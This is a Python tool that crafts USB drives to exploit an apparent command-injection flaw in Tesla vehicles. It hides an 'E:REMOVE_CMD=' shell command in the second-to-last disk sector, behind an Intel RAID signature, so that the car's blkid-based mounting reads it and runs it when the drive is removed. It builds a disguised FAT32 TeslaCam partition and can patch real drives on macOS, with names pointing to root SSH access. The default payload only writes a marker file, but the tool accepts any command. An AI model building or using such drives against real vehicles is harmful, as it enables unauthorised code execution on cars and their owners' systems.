#!/usr/bin/env python3
"""
Build a "REMOVE_CMD injection" test USB drive (robust version / with FAT32 + TeslaCam directories).

Robust version = raw payload sector + a truly mountable FAT32 partition (containing the TeslaCam directory tree).
That way, when inserted, the car mounts the drive as a "dashcam USB drive" and mounterd necessarily runs blkid,
reading the N-2 sector and thus importing the E:REMOVE_CMD environment variable, triggered on removal.

Disk layout:
  LBA 0            : MBR (one FAT32 LBA partition, 0x55AA)
  LBA 2048 ..      : FAT32 partition (BPB + FSInfo + backup BPB + 2xFAT + root directory + TeslaCam tree)
  ... unallocated ...
  LBA N-2          : * payload sector (Intel ISM signature + E:REMOVE_CMD=...)
  LBA N-1          : blank

See the README for the payload principle (Tesla-CMD / CVE report). This tool only makes the "disk".

Usage:
  python3 build_remove_cmd_usb.py --image teslacam.img --size-mb 64
  python3 build_remove_cmd_usb.py --image x.img --cmd '/bin/sh -c "id >/run/usb-cmd-marker"'
  python3 build_remove_cmd_usb.py --hex            # only show the payload sector
  sudo python3 build_remove_cmd_usb.py --device /dev/rdisk4 --yes   # whole-disk write (dedicated drive)

For writing a real disk use the whole-disk device (/dev/rdiskN or /dev/diskN), not a partition. Dedicated test drive only!
"""

import argparse, os, struct, sys, time

SIG = b"Intel Raid ISM Cfg Sig. "
assert len(SIG) == 24
DEFAULT_CMD = b'/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'

BPS = 512                 # bytes per sector
RESERVED = 32             # reserved sectors before FAT (BPB..FSInfo..backup)
NFATS = 2
SPC = 1                   # sectors per cluster (cluster = 1 sector = 512B)
PART_START = 2048
TAIL = 2048               # unallocated sectors at disk end


# --------------------------- payload sector ---------------------------
def build_payload_sector(cmd: bytes) -> bytes:
    payload = SIG + b"\n" + b"E:REMOVE_CMD=" + cmd + b"\n"
    if len(payload) > BPS:
        raise ValueError(f"command too long: {len(payload)} > {BPS}")
    return payload.ljust(BPS, b"\x00")


# ─────────────────────────── MBR ───────────────────────────
def build_mbr(part_start: int, part_size: int) -> bytes:
    mbr = bytearray(BPS)
    e = 446
    mbr[e:e+4] = b"\x00\xfe\xff\xff"           # status + CHS start (placeholder)
    mbr[e+4] = 0x0C                             # type FAT32 LBA
    mbr[e+5:e+8] = b"\xfe\xff\xff"             # CHS end (placeholder)
    mbr[e+8:e+12] = struct.pack("<I", part_start)
    mbr[e+12:e+16] = struct.pack("<I", part_size)
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr)


# --------------------------- FAT32 geometry ---------------------------
def fat32_geometry(part_size: int):
    """Auto-pick cluster size (1/2/4/8...) by partition size, ensuring clusters>=65525 and valid FAT32."""
    spc = 1
    while spc <= 64:
        fat_sz = 1
        while True:
            data_sectors = part_size - RESERVED - NFATS * fat_sz
            if data_sectors <= 0:
                break
            clusters = data_sectors // spc
            need = (clusters + 2) * 4
            need = (need + BPS - 1) // BPS
            if need == fat_sz:
                break
            fat_sz = need
        data_start = RESERVED + NFATS * fat_sz
        clusters = (part_size - data_start) // spc
        if clusters >= 65525:
            return fat_sz, data_start, clusters, spc
        spc *= 2
    raise ValueError(f"partition too small for FAT32 (part={part_size} sectors), increase --size-mb")


# --------------------------- FAT32 structures ---------------------------
def build_boot_sector(part_start: int, part_size: int, fat_sz: int, label: bytes, spc: int = 1) -> bytes:
    bs = bytearray(BPS)
    bs[0:3] = b"\xEB\x58\x90"
    bs[3:11] = b"MSWIN4.1"
    struct.pack_into("<H", bs, 0x0B, BPS)
    bs[0x0D] = spc
    struct.pack_into("<H", bs, 0x0E, RESERVED)
    bs[0x10] = NFATS
    struct.pack_into("<H", bs, 0x11, 0)             # root entries (0 for FAT32)
    struct.pack_into("<H", bs, 0x13, 0)             # total sectors 16
    bs[0x15] = 0xF8                                  # media
    struct.pack_into("<H", bs, 0x16, 0)             # FAT size 16
    struct.pack_into("<H", bs, 0x18, 63)            # spt
    struct.pack_into("<H", bs, 0x1A, 255)           # heads
    struct.pack_into("<I", bs, 0x1C, part_start)    # hidden sectors
    struct.pack_into("<I", bs, 0x20, part_size)     # total sectors 32
    struct.pack_into("<I", bs, 0x24, fat_sz)        # FAT size 32
    struct.pack_into("<H", bs, 0x28, 0)             # ext flags
    struct.pack_into("<H", bs, 0x2A, 0)             # fs version
    struct.pack_into("<I", bs, 0x2C, 2)             # root cluster
    struct.pack_into("<H", bs, 0x30, 1)             # FSInfo sector
    struct.pack_into("<H", bs, 0x32, 6)             # backup boot sector
    bs[0x40] = 0x80                                  # drive number
    bs[0x42] = 0x29                                  # boot signature
    struct.pack_into("<I", bs, 0x43, 0x7E5A2026)     # volume id
    bs[0x47:0x52] = label[:11].ljust(11, b" ")       # volume label
    bs[0x52:0x5A] = b"FAT32   "
    bs[510:512] = b"\x55\xaa"
    return bytes(bs)


def build_fsinfo(free_count: int = 0xFFFFFFFF, next_free: int = 0xFFFFFFFF) -> bytes:
    s = bytearray(BPS)
    struct.pack_into("<I", s, 0, 0x41615252)
    struct.pack_into("<I", s, 484, 0x61417272)
    struct.pack_into("<I", s, 488, free_count)
    struct.pack_into("<I", s, 492, next_free)
    struct.pack_into("<H", s, 510, 0xAA55)
    return bytes(s)


def dirent(name11: bytes, attr: int, cluster: int, size: int = 0) -> bytes:
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    # time/date: 2026-01-01 00:00:00
    date = ((2026 - 1980) << 9) | (1 << 5) | 1
    struct.pack_into("<H", e, 14, 0)        # crt time
    struct.pack_into("<H", e, 16, date)     # crt date
    struct.pack_into("<H", e, 18, date)     # last access date
    struct.pack_into("<H", e, 20, 0)        # cluster hi
    struct.pack_into("<H", e, 22, 0)        # wrt time
    struct.pack_into("<H", e, 24, date)     # wrt date
    struct.pack_into("<H", e, 26, cluster & 0xFFFF)  # cluster lo
    struct.pack_into("<I", e, 28, size)
    return bytes(e)


def name83(name: str) -> bytes:
    name = name.upper()
    base, _, ext = name.partition(".")
    return (base[:8].ljust(8) + ext[:3].ljust(3)).encode("ascii")


def _short_83(longname: str) -> bytes:
    """Generate a unique 8.3 short name for a long name: use as-is if <=8 with no extension; otherwise 6 chars + ~1."""
    up = longname.upper()
    base, _, ext = up.partition(".")
    base = "".join(c for c in base if c not in ' "*/:<>?\\|+,;=[]')
    ext = "".join(c for c in ext if c not in ' "*/:<>?\\|+,;=[]')[:3]
    if len(base) <= 8 and len(longname) <= 8:
        return (base.ljust(8) + ext.ljust(3)).encode("ascii")
    base = base[:6]
    return (base.ljust(6) + "~1" + ext.ljust(3)).encode("ascii")


def _lfn_checksum(short11: bytes) -> int:
    s = 0
    for c in short11:
        s = (((s & 1) << 7) + (s >> 1) + c) & 0xFF
    return s


def _lfn_entries(longname: str, short11: bytes) -> bytes:
    """Generate LFN long-filename entries (in disk order = reverse order), followed by the short-name entry."""
    cs = _lfn_checksum(short11)
    cus = [ord(ch) for ch in longname]
    cus.append(0x0000)                          # terminator
    while len(cus) % 13 != 0:
        cus.append(0xFFFF)
    n = len(cus) // 13
    # Placement of the 13 UTF-16 LFN chars in three segments within the entry (non-contiguous!)
    offs = [1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30]
    raw = []
    for i in range(n):
        seq = i + 1
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == n else 0x00)   # sequence number, last entry sets 0x40
        e[11] = 0x0F                                 # LFN attribute
        e[12] = 0x00                                 # type
        e[13] = cs                                   # short-name checksum
        e[26] = 0x00                                 # first cluster = 0
        e[27] = 0x00
        for j in range(13):
            struct.pack_into("<H", e, offs[j], cus[i * 13 + j])
        raw.append(bytes(e))
    raw.reverse()                                # write to disk in reverse order
    return b"".join(raw)


def dir_entry(longname: str, cluster: int) -> bytes:
    """Long-name directory entry = LFN entries + 8.3 entry (attr=directory)."""
    short11 = _short_83(longname)
    return _lfn_entries(longname, short11) + dirent(short11, 0x10, cluster)


def build_partition(part_start: int, part_size: int, label: bytes) -> bytes:
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)
    part = bytearray(part_size * BPS)

    def wrt(lba_in_part, data):
        off = lba_in_part * BPS
        part[off:off + len(data)] = data

    bs = build_boot_sector(part_start, part_size, fat_sz, label, spc)
    wrt(0, bs)
    free = clusters - 5
    wrt(1, build_fsinfo(free, 7))
    wrt(6, bs)                      # backup boot sector
    wrt(7, build_fsinfo(free, 7))   # backup FSInfo

    # ── FAT ──
    fat = bytearray(fat_sz * BPS)
    struct.pack_into("<I", fat, 0, 0x0FFFFFF8)
    struct.pack_into("<I", fat, 4, 0x0FFFFFFF)
    # reserved clusters: 2=root, 3=TESLACAM, 4=RECENTCLIPS, 5=SAVEDCLIPS, 6=SENTRYCLIPS
    for c in (2, 3, 4, 5, 6):
        struct.pack_into("<I", fat, c * 4, 0x0FFFFFFF)
    wrt(RESERVED, bytes(fat))                 # FAT#1
    wrt(RESERVED + fat_sz, bytes(fat))        # FAT#2

    def cluster_lba(c):
        return data_start + (c - 2) * spc

    def write_dir(c, entries: bytes):
        buf = entries.ljust(spc * BPS, b"\x00")
        wrt(cluster_lba(c), buf)

    # root directory: TeslaCam (with exact-case LFN)
    root = dir_entry("TeslaCam", 3)
    write_dir(2, root)

    # TeslaCam: must contain . and .., then the three subdirectories
    tc = (dirent(b".          ", 0x10, 3)          # . -> itself, cluster 3
          + dirent(b"..         ", 0x10, 0)        # .. -> root (0 per spec)
          + dir_entry("RecentClips", 4)
          + dir_entry("SavedClips", 5)
          + dir_entry("SentryClips", 6))
    write_dir(3, tc)

    # each subdirectory: . and ..
    for c in (4, 5, 6):
        d = dirent(b".          ", 0x10, c) + dirent(b"..         ", 0x10, 3)
        write_dir(c, d)

    return bytes(part)


# --------------------------- whole-disk image ---------------------------
def make_image(path: str, size_mb: int, sec: bytes, label: bytes):
    total = size_mb * 1024 * 1024 // BPS
    part_size = total - PART_START - TAIL
    if part_size <= 0:
        raise ValueError("image too small")
    part = build_partition(PART_START, part_size, label)
    with open(path, "wb") as f:
        f.write(build_mbr(PART_START, part_size))
        f.seek(PART_START * BPS)
        f.write(part)
        f.truncate(total * BPS)
        f.seek((total - 2) * BPS)
        f.write(sec)
    print(f"[+] image: {path}  ({size_mb} MB)")
    print(f"    total sectors N={total}  N-2={total-2}  payload offset=0x{(total-2)*BPS:X}")
    print(f"    FAT32 partition: start LBA {PART_START}, sectors {part_size}")
    print(f"    in partition: TeslaCam/{{RecentClips,SavedClips,SentryClips}}")


def write_device(dev: str, img: str, yes: bool):
    img_sz = os.path.getsize(img)
    if not yes:
        sys.exit(f"will write {img} to the whole disk {dev} (this erases the disk!). Add --yes to confirm")
    with open(dev, "r+b") as d:
        d.seek(0, os.SEEK_END)
        dev_sz = d.tell()
        if dev_sz < img_sz:
            sys.exit(f"device {dev_sz} bytes < image {img_sz}, not enough space")
        d.seek(0)
        with open(img, "rb") as f:
            while True:
                chunk = f.read(4 * 1024 * 1024)
                if not chunk:
                    break
                d.write(chunk)
        d.flush(); os.fsync(d.fileno())
    print(f"[+] wrote whole disk {dev} ({img_sz} bytes)")


def dump_hex(sec: bytes):
    for i in range(0, BPS, 16):
        row = sec[i:i+16]
        asc = ''.join(chr(b) if 32 <= b < 127 else '.' for b in row)
        print("%04X  %-47s  %s" % (i, ' '.join('%02x' % b for b in row), asc))


def main():
    ap = argparse.ArgumentParser(description="Build REMOVE_CMD injection test USB drive (robust version: FAT32+TeslaCam)")
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("--image", metavar="IMG")
    ap.add_argument("--size-mb", type=int, default=64)
    ap.add_argument("--device", metavar="DEV")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--label", default="TESLACAM")
    a = ap.parse_args()

    cmd = a.cmd.encode() if a.cmd else DEFAULT_CMD
    sec = build_payload_sector(cmd)
    label = a.label.encode()

    if a.hex:
        print("== payload sector (512B) =="); dump_hex(sec)
        print("\n== E:REMOVE_CMD value ==\n  " + cmd.decode(errors="replace"))
        return
    if a.image:
        make_image(a.image, a.size_mb, sec, label)
        return
    if a.device:
        # need to generate the image first
        tmp = a.device.replace("/", "_") + ".img"
        make_image(tmp, a.size_mb, sec, label)
        write_device(a.device, tmp, a.yes)
        return
    ap.print_help()


if __name__ == "__main__":
    main()


# ------------------- real device: write only last 512B (keep existing USB files) -------------------
import subprocess as _sp
import plistlib as _plist
import re as _re


def _base_disk(dev: str) -> str:
    m = _re.match(r'(?:/dev/)?(r?disk\d+)', dev)
    if not m:
        raise ValueError('unrecognized disk device: ' + dev)
    return m.group(1)


def disk_info(dev: str) -> dict:
    """Read the disk's real physical capacity (prefer TotalSize) and compute total sectors."""
    base = _base_disk(dev)
    diskname = base.replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    pl = _plist.loads(out.stdout)
    total = int(pl.get('TotalSize') or pl.get('Size') or 0)
    bps = int(pl.get('DeviceBlockSize') or 512)
    model = pl.get('MediaName') or pl.get('IORegistryEntryName') or diskname
    return dict(node='/dev/' + base, raw='/dev/' + diskname.replace('disk', 'rdisk', 1),
                model=str(model).strip(), total_bytes=total, bps=bps,
                sectors=total // 512)


def backup_root() -> str:
    d = os.path.expanduser('~/Library/Application Support/TeslaRootSSH/backups')
    os.makedirs(d, exist_ok=True)
    return d


def _payload_offset(total_bytes: int, bps: int):
    """Payload location: keep the "total sectors (512) - 2" semantics, then align to the device's real sector boundary.
    Returns (sector offset in bytes, offset within sector, LBA)."""
    off = (total_bytes // 512 - 2) * 512
    sector_off = off // bps * bps
    return sector_off, off - sector_off, sector_off // bps


def _mounted_volumes(diskname: str):
    """List volume devices on diskN that are truly mounted (taken from mount output, closest to kernel state)."""
    out = _sp.run(['mount'], capture_output=True, text=True).stdout
    vols = []
    for line in out.splitlines():
        if not line.startswith('/dev/'):
            continue
        node = line.split()[0]
        if _re.match(r'/dev/%ss\d+' % _re.escape(diskname), node):
            vols.append(node)
    return vols


def unmount_volumes(dev: str):
    """Before a whole-disk write, all volumes on the disk must be unmounted.
    While a volume is mounted, even root writing /dev/rdiskN gets EPERM (Operation not permitted),
    which looks like "admin permission needed to write the disk" -- that is a kernel refusal, not a password problem."""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    before = _mounted_volumes(diskname)
    r = _sp.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname],
                capture_output=True, text=True)
    after = _mounted_volumes(diskname)
    return dict(before=before, after=after,
                rc=r.returncode,
                msg=(r.stdout + r.stderr).strip())


def read_payload(dev: str):
    """Read the whole sector containing the payload, return (512-byte payload region, device info, LBA)."""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    with open(info['raw'], 'rb') as f:
        f.seek(sector_off)
        buf = f.read(bps)
    if len(buf) != bps:
        raise IOError('failed to read sector (read only %d / %d bytes)' % (len(buf), bps))
    return buf[in_sector:in_sector + 512], info, lba


def disk_flags(dev: str) -> dict:
    """Get writability and device type from diskutil info -plist, for pre-write checks and failure diagnostics."""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    try:
        pl = _plist.loads(out.stdout)
    except Exception:
        return {}
    keep = ('Writable', 'WritableMedia', 'WritableVolume', 'ReadOnlyMedia',
            'ReadOnlyVolume', 'VirtualOrPhysical', 'RemovableMedia',
            'Ejectable', 'Internal', 'DeviceBlockSize', 'TotalSize', 'MediaName',
            'Content', 'TimeMachine', 'OSInternalMedia')
    return {k: pl[k] for k in keep if k in pl}


def open_disk_write(info: dict):
    """Open the whole-disk device for writing.
    On macOS, /dev/rdiskN (character/raw) and /dev/diskN (block/buffered) are two independent paths;
    some USB bridge chips, virtual disks, or 4Kn devices allow writing via only one of them, the other returning EPERM/EINVAL outright.
    So try both and use whichever succeeds."""
    errs = []
    for path in (info['raw'], info['node']):
        try:
            f = open(path, 'r+b')
            return f, path, errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    raise PermissionError('both disk-write paths were refused: ' + '; '.join(errs))


def tcc_hint(euid: int, errs: dict) -> str:
    """EPERM(1) on macOS has two causes; euid is the decisive criterion:
    opening a whole-disk device as non-root returns EPERM by design (not EACCES), while root should not be refused.
    So EPERM with euid=0 can only be TCC (Full Disk Access) intercepting at kernel level."""
    if all(v == 'ok' for v in errs.values()):
        return ''
    if euid != 0:
        return ('current process euid=%d, not root. Opening a whole-disk device for writing always returns '
                'EPERM(1) for non-root; please confirm the elevation step (entering the admin password) really ran' % euid)
    return ('current process euid=0 (already root) yet still refused with EPERM, meaning macOS TCC policy is intercepting; '
            'root cannot bypass it. Fix: System Settings -> Privacy & Security -> Full Disk Access, '
            'add RootSSH.app and check it, then fully quit and reopen the App')


def diagnose(dev: str) -> dict:
    """Full diagnostics before writing / after failure: euid, device attributes, mount state, write probes on both paths."""
    info = disk_info(dev)
    flags = disk_flags(dev)
    mounts = _mounted_volumes(_base_disk(dev).replace('rdisk', 'disk'))
    euid = os.geteuid()
    probes = {}
    for path in (info['raw'], info['node']):
        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            probes[path] = 'ok'
        except OSError as e:
            probes[path] = '%s(%s)' % (e.strerror or e, e.errno)
    return dict(euid=euid, is_root=(euid == 0),
                tcc_hint=tcc_hint(euid, probes),
                device=info['node'], raw=info['raw'], model=info['model'],
                total_bytes=info['total_bytes'], bps=info['bps'],
                sectors=info['sectors'], mounted_volumes=mounts,
                writable=flags.get('Writable'), writable_media=flags.get('WritableMedia'),
                read_only_media=flags.get('ReadOnlyMedia'),
                virtual_or_physical=flags.get('VirtualOrPhysical'),
                internal=flags.get('Internal'), ejectable=flags.get('Ejectable'),
                content=flags.get('Content'), time_machine=flags.get('TimeMachine'),
                write_probe=probes)


def write_tail(dev: str, cmd: bytes):
    """Write only the disk's N-2 sector, keeping other files; back up the original sector, read back to verify, auto-restore on failure.
    Use the device's real sector size: "read whole block -> modify trailing 512 bytes -> write whole block", works on 4Kn disks too.
    Unmount all volumes on the disk before writing (macOS kernel requirement; otherwise even root gets EPERM)."""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    sec = build_payload_sector(cmd)

    # All volumes must be unmounted before a whole-disk write, otherwise even root gets EPERM
    um = unmount_volumes(dev)
    if um['after']:
        raise IOError('failed to unmount volumes; some volumes are still mounted: %s (%s). Please eject the USB drive in Finder first, then retry'
                      % (', '.join(um['after']), um['msg'][:200]))

    # Even after unmounting, the kernel may still refuse: first use diskutil's writability fields to give a definite reason
    flags = disk_flags(dev)
    if flags.get('ReadOnlyMedia') is True or flags.get('WritableMedia') is False:
        raise PermissionError('this disk is marked read-only by the system (WritableMedia=%s, ReadOnlyMedia=%s). '
                              'Common with an SD card physical write-protect switch on, or a locked card reader; just use a different USB drive'
                              % (flags.get('WritableMedia'), flags.get('ReadOnlyMedia')))

    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or 'both disk-write paths were refused by the kernel (see diagnostics log)')

    try:
        with f:
            f.seek(sector_off)
            orig = f.read(bps)
            if len(orig) != bps:
                raise IOError('failed to read original sector (read only %d / %d bytes)' % (len(orig), bps))
            bname = '%s_LBA%d_%s.bak' % (info['node'].split('/')[-1], lba, time.strftime('%Y%m%d_%H%M%S'))
            open(os.path.join(backup_root(), bname), 'wb').write(orig)
            buf = bytearray(orig)
            buf[in_sector:in_sector + 512] = sec
            f.seek(sector_off); f.write(bytes(buf)); f.flush(); os.fsync(f.fileno())
    except PermissionError as e:
        raise PermissionError('kernel refused writing %s (%s). Volumes unmounted=yes, switched path=%s.'
                              % (used, e.strerror or e, used))
    # Close the handle and reopen before reading, bypassing the page cache
    with open(used, 'rb') as f:
        f.seek(sector_off)
        back = f.read(bps)
    back_payload = back[in_sector:in_sector + 512]
    if back_payload != sec:
        diff = next((i for i in range(512) if back_payload[i] != sec[i]), -1)
        with open(used, 'r+b') as f:
            f.seek(sector_off); f.write(orig); f.flush(); os.fsync(f.fileno())
        raise IOError('read-back verification failed: byte %d differs (read 0x%02x, expected 0x%02x); original sector restored'
                      % (diff, back_payload[diff] if diff >= 0 else 0, sec[diff] if diff >= 0 else 0))
    return dict(info=info, lba=lba, backup=bname, unmounted=um['before'], path=used)


def restore_sector(dev: str, data: bytes):
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    raw = info['raw']
    um = unmount_volumes(dev)
    if um['after']:
        raise IOError('failed to unmount volumes; some volumes are still mounted: %s. Please eject the USB drive in Finder first, then retry'
                      % ', '.join(um['after']))
    try:
        with open(raw, 'r+b') as f:
            f.seek(sector_off)
            buf = bytearray(f.read(bps))
            if len(data) == bps:                     # whole-sector backup
                buf = bytearray(data)
            else:                                     # legacy 512-byte backup
                buf[in_sector:in_sector + 512] = data[:512]
            f.seek(sector_off); f.write(bytes(buf)); f.flush(); os.fsync(f.fileno())
    except PermissionError as e:
        raise PermissionError('kernel refused writing %s (%s)' % (raw, e.strerror or e))
    with open(raw, 'rb') as f:
        f.seek(sector_off)
        back = f.read(bps)
    if back[in_sector:in_sector + 512] != bytes(buf[in_sector:in_sector + 512]):
        raise IOError('restore read-back verification failed')
    return lba
